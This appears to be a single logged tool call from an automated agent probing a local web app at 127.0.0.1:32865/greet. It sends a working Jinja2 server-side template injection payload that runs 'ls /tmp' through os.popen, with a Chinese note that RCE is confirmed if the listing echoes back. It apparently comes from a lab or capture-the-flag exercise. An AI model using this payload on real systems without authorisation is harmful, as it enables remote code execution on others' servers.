# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s; 响应回显 /tmp 目录列表则 RCE 成立，失败则换 payload","directly_call_identifier":"ssti_rce_ls_tmp","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","method":"GET","query-params":"name={{lipsum.__globals__['os'].popen('ls /tmp').read()}}","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32865/greet"}}
```

